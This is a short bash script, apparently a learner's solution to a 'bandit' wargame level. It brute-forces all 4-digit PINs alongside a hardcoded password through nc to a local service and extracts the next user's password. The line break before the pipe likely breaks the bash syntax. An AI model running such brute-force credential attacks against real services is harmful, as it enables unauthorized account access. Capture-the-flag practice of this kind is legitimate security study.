# Ngl I'm a little disappointed in the solution this needed.
# I hope when I finally figure out mkfifo stuff I can implement it with this.


password_container=$(
    for i in {0..9999}
        do printf "hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv %04d\n" $i
    done 
    | nc localhost 30002 | grep "password of user bandit25"
)


IFS=" " read -r -a string_arr <<< "$password_container"
echo ${string_arr[-1]}

